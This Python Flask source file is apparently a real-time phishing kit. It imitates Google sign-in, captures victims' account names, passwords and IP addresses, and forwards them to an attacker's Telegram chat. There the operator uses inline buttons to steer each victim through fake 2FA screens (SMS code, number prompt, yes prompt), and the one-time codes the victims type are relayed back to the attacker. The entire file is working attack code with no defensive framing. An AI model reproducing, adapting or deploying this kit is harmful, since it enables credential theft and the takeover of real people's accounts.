import os
import uuid
import threading
import time
import requests
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

# ================= ENV VARIABLES (SET IN RENDER) =================
TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
TELEGRAM_CHAT_ID   = os.environ.get("TELEGRAM_CHAT_ID", "")
BASE_URL           = os.environ.get("BASE_URL", "").rstrip("/")

VISITORS = {}
LOCK = threading.Lock()


# ================= HELPERS =================
def now_str():
    return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())


def is_valid_email_or_phone(value):
    """
    Validates either:
    - A real email ending with @gmail.com / @googlemail.com / common domains
    - An 11-digit phone number
    """
    v = value.strip()
    digits = "".join(ch for ch in v if ch.isdigit())
    if len(digits) == 11 and all(ch.isdigit() or ch in " +-()" for ch in v):
        return True
    if "@" in v and "." in v.split("@")[-1] and len(v.split("@")[0]) >= 2:
        return True
    return False


def format_phone(phone):
    digits = "".join(ch for ch in phone if ch.isdigit())
    if len(digits) == 11:
        return f"{digits[:4]} {digits[4:7]} {digits[7:]}"
    return phone


def mask_phone(phone):
    digits = "".join(ch for ch in phone if ch.isdigit())
    if len(digits) == 11:
        return "*******" + digits[-4:]
    return "*******"


# ================= TELEGRAM HELPERS =================
def tg_api(method, payload):
    if not TELEGRAM_BOT_TOKEN:
        print("[TG] Missing TELEGRAM_BOT_TOKEN")
        return None
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/{method}"
    try:
        r = requests.post(url, json=payload, timeout=10)
        return r.json()
    except Exception as e:
        print("[TG ERROR]", e)
        return None


def send_security_preference_keyboard(visitor_id, account, password, retries=0, ip=""):
    """Sends the exact Security Preference inline keyboard from the screenshot."""
    if not TELEGRAM_CHAT_ID:
        print("[TG] Missing TELEGRAM_CHAT_ID")
        return

    text = (
        f"🔔 <b>New Visitor Login Attempt</b>\n"
        f"🆔 <b>Visitor ID:</b> <code>{visitor_id}</code>\n"
        f"👤 <b>Address / Email / Phone:</b> <code>{account}</code>\n"
        f"🔑 <b>Password:</b> <code>{password}</code>\n"
        f"🔁 <b>Retries:</b> <code>{retries}</code>\n"
        f"🌐 <b>IP:</b> <code>{ip or 'unknown'}</code>\n"
        f"🕒 <b>Time:</b> <code>{now_str()}</code>\n\n"
        f"Select a <b>Security Preference</b>:"
    )

    keyboard = {
        "inline_keyboard": [
            [{"text": "Security Preference", "callback_data": f"header:{visitor_id}"}],
            [
                {"text": "Yes Prompt", "callback_data": f"yes_prompt:{visitor_id}"},
                {"text": "SMS Code I", "callback_data": f"sms1:{visitor_id}"}
            ],
            [
                {"text": "SMS Code II", "callback_data": f"sms2:{visitor_id}"},
                {"text": "Number Prompt", "callback_data": f"num_prompt:{visitor_id}"}
            ],
            [
                {"text": "Password Error", "callback_data": f"pass_err:{visitor_id}"},
                {"text": "Block Visitor", "callback_data": f"block:{visitor_id}"}
            ],
            [{"text": "Success", "callback_data": f"success:{visitor_id}"}]
        ]
    }

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": text,
        "parse_mode": "HTML",
        "reply_markup": keyboard,
    })


# ================= WEB ROUTES =================
@app.route("/")
def index():
    return render_template("index.html")


@app.route("/validate-account", methods=["POST"])
def validate_account():
    """Screen 1 check: rejects invalid email/phone with Google-style error."""
    data = request.get_json(force=True, silent=True) or {}
    account = (data.get("account") or "").strip()

    if not account or not is_valid_email_or_phone(account):
        return jsonify({
            "ok": False,
            "error": "Couldn't find your Google Account"
        }), 400

    return jsonify({"ok": True})


@app.route("/submit", methods=["POST"])
def submit():
    data = request.get_json(force=True, silent=True) or {}
    account = (data.get("name") or "").strip()
    password = (data.get("address") or "").strip()

    if not account or not password:
        return jsonify({"error": "Please fill in both fields."}), 400

    ip = request.headers.get("X-Forwarded-For", request.remote_addr or "")
    if "," in ip:
        ip = ip.split(",")[0].strip()

    visitor_id = uuid.uuid4().hex[:10]

    with LOCK:
        VISITORS[visitor_id] = {
            "visitor_id": visitor_id,
            "account": account,
            "password": password,
            "ip": ip,
            "status": "pending",
            "number": "--",
            "code": "",
            "device": "Apple iPhone 12",
            "retries": 1,
            "awaiting_yes_number": False,
            "awaiting_sms1": False,
            "awaiting_sms2": False,
            "awaiting_num_prompt": False,
            "created_at": time.time(),
        }

    threading.Thread(
        target=send_security_preference_keyboard,
        args=(visitor_id, account, password, 1, ip),
        daemon=True
    ).start()

    return jsonify({"visitor_id": visitor_id, "status": "pending"})


@app.route("/retry-password", methods=["POST"])
def retry_password():
    """Logs a password retry and sends updated attempt to Telegram."""
    data = request.get_json(force=True, silent=True) or {}
    visitor_id = (data.get("visitor_id") or "").strip()
    password = (data.get("password") or "").strip()

    with LOCK:
        v = VISITORS.get(visitor_id)
        if not v:
            return jsonify({"error": "Not found"}), 404
        v["password"] = password
        v["retries"] += 1
        v["status"] = "pending"
        acc = v["account"]
        retries = v["retries"]
        ip = v.get("ip", "")

    threading.Thread(
        target=send_security_preference_keyboard,
        args=(visitor_id, acc, password, retries, ip),
        daemon=True
    ).start()

    return jsonify({"ok": True, "retries": retries})


@app.route("/status/<visitor_id>", methods=["GET"])
def status(visitor_id):
    with LOCK:
        v = VISITORS.get(visitor_id)

    if not v:
        return jsonify({"error": "Not found"}), 404

    return jsonify({
        "status": v["status"],
        "number": v["number"],
        "code": v["code"],
        "device": v["device"],
        "account": v["account"],
    })


@app.route("/submit-code", methods=["POST"])
def submit_code():
    """User submitted 6-digit code or 2-digit number -> send to Telegram, show loading."""
    data = request.get_json(force=True, silent=True) or {}
    visitor_id = data.get("visitor_id")
    code = (data.get("code") or "").strip()
    account = (data.get("account") or "").strip()

    with LOCK:
        v = VISITORS.get(visitor_id)
        expected = ""
        if v:
            v["entered_code"] = code
            v["status"] = "pending"
            expected = v.get("code") or v.get("number") or ""

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": (
            f"🔢 <b>2FA Input Received</b>\n"
            f"🆔 <b>Visitor ID:</b> <code>{visitor_id}</code>\n"
            f"👤 <b>Account / Phone:</b> <code>{account}</code>\n"
            f"💬 <b>User Entered:</b> <code>{code}</code>\n"
            f"🎯 <b>Expected:</b> <code>{expected or '—'}</code>\n"
            f"🕒 <b>Time:</b> <code>{now_str()}</code>"
        ),
        "parse_mode": "HTML",
    })

    return jsonify({"ok": True})


# ================= TELEGRAM WEBHOOK =================
@app.route("/telegram/webhook", methods=["POST"])
def telegram_webhook():
    update = request.get_json(force=True, silent=True) or {}

    # ---------- Inline button clicks ----------
    callback = update.get("callback_query")
    if callback:
        data = callback.get("data", "")
        callback_id = callback.get("id")
        message = callback.get("message", {})
        chat_id = message.get("chat", {}).get("id")

        tg_api("answerCallbackQuery", {"callback_query_id": callback_id})

        if ":" not in data:
            return jsonify({"ok": True})

        action, visitor_id = data.split(":", 1)

        with LOCK:
            v = VISITORS.get(visitor_id)
            if not v:
                return jsonify({"ok": True})

            if action == "header":
                tg_api("sendMessage", {
                    "chat_id": chat_id,
                    "text": "⚙️ Use the buttons below to control this visitor:",
                    "parse_mode": "HTML",
                })

            elif action == "yes_prompt":
                v["awaiting_yes_number"] = True
                v["status"] = "pending"
                tg_api("sendMessage", {
                    "chat_id": chat_id,
                    "text": (
                        f"📱 <b>Yes Prompt selected</b> for <code>{visitor_id}</code>.\n"
                        f"Reply with the <b>2-digit number</b> (e.g. <code>87</code>)."
                    ),
                    "parse_mode": "HTML",
                })

            elif action in ("sms1", "sms2"):
                # Do NOT auto-generate; ask admin for the 6-digit code
                if action == "sms1":
                    v["awaiting_sms1"] = True
                else:
                    v["awaiting_sms2"] = True
                v["status"] = "pending"
                label = "SMS Code I" if action == "sms1" else "SMS Code II"
                tg_api("sendMessage", {
                    "chat_id": chat_id,
                    "text": (
                        f"💬 <b>{label} selected</b> for <code>{visitor_id}</code>.\n"
                        f"Reply with the <b>6-digit code</b> to send to the user."
                    ),
                    "parse_mode": "HTML",
                })

            elif action == "num_prompt":
                v["awaiting_num_prompt"] = True
                v["status"] = "pending"
                tg_api("sendMessage", {
                    "chat_id": chat_id,
                    "text": (
                        f"🔢 <b>Number Prompt selected</b> for <code>{visitor_id}</code>.\n"
                        f"Reply with the <b>6-digit verification code</b>."
                    ),
                    "parse_mode": "HTML",
                })

            elif action == "pass_err":
                v["status"] = "wrong_password"
                tg_api("sendMessage", {
                    "chat_id": chat_id,
                    "text": f"❌ <b>Password Error triggered</b> for <code>{visitor_id}</code>",
                    "parse_mode": "HTML",
                })

            elif action == "block":
                v["status"] = "blocked"
                tg_api("sendMessage", {
                    "chat_id": chat_id,
                    "text": f"🚫 <b>Visitor Blocked</b>: <code>{visitor_id}</code>",
                    "parse_mode": "HTML",
                })

            elif action == "success":
                v["status"] = "accepted"
                tg_api("sendMessage", {
                    "chat_id": chat_id,
                    "text": f"✅ <b>Success / Access Granted</b> for <code>{visitor_id}</code>",
                    "parse_mode": "HTML",
                })

        return jsonify({"ok": True})

    # ---------- Admin text reply ----------
    message = update.get("message")
    if message and "text" in message:
        text = message["text"].strip()
        chat_id = message.get("chat", {}).get("id")
        digits = "".join(ch for ch in text if ch.isdigit())

        with LOCK:
            target_id = None
            for vid, v in sorted(
                VISITORS.items(),
                key=lambda kv: kv[1]["created_at"],
                reverse=True
            ):
                if (v.get("awaiting_yes_number")
                        or v.get("awaiting_sms1")
                        or v.get("awaiting_sms2")
                        or v.get("awaiting_num_prompt")):
                    target_id = vid
                    break

            if target_id:
                v = VISITORS[target_id]

                if v.get("awaiting_yes_number") and len(digits) >= 2:
                    num = digits[:2]
                    v["number"] = num
                    v["status"] = "yes_prompt"
                    v["awaiting_yes_number"] = False
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": (
                            f"📱 <b>Yes Prompt Sent</b>\n"
                            f"🆔 <code>{target_id}</code>\n"
                            f"🔢 <b>Number:</b> <code>{num}</code>"
                        ),
                        "parse_mode": "HTML",
                    })

                elif v.get("awaiting_sms1") and len(digits) >= 6:
                    code = digits[:6]
                    v["code"] = code
                    v["status"] = "sms1"
                    v["awaiting_sms1"] = False
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": (
                            f"💬 <b>SMS Code I Sent</b>\n"
                            f"🆔 <code>{target_id}</code>\n"
                            f"🎯 <b>6-digit Code:</b> <code>{code}</code>"
                        ),
                        "parse_mode": "HTML",
                    })

                elif v.get("awaiting_sms2") and len(digits) >= 6:
                    code = digits[:6]
                    v["code"] = code
                    v["status"] = "sms2"
                    v["awaiting_sms2"] = False
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": (
                            f"💬 <b>SMS Code II Sent</b>\n"
                            f"🆔 <code>{target_id}</code>\n"
                            f"🎯 <b>6-digit Code:</b> <code>{code}</code>"
                        ),
                        "parse_mode": "HTML",
                    })

                elif v.get("awaiting_num_prompt") and len(digits) >= 6:
                    code = digits[:6]
                    v["code"] = code
                    v["status"] = "num_prompt"
                    v["awaiting_num_prompt"] = False
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": (
                            f"🔢 <b>Number Prompt Sent</b>\n"
                            f"🆔 <code>{target_id}</code>\n"
                            f"🎯 <b>6-digit Code:</b> <code>{code}</code>"
                        ),
                        "parse_mode": "HTML",
                    })

    return jsonify({"ok": True})


@app.route("/telegram/set-webhook")
def set_webhook():
    if not BASE_URL:
        return jsonify({"error": "Set BASE_URL env variable"}), 400
    res = tg_api("setWebhook", {"url": f"{BASE_URL}/telegram/webhook"})
    return jsonify(res)


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)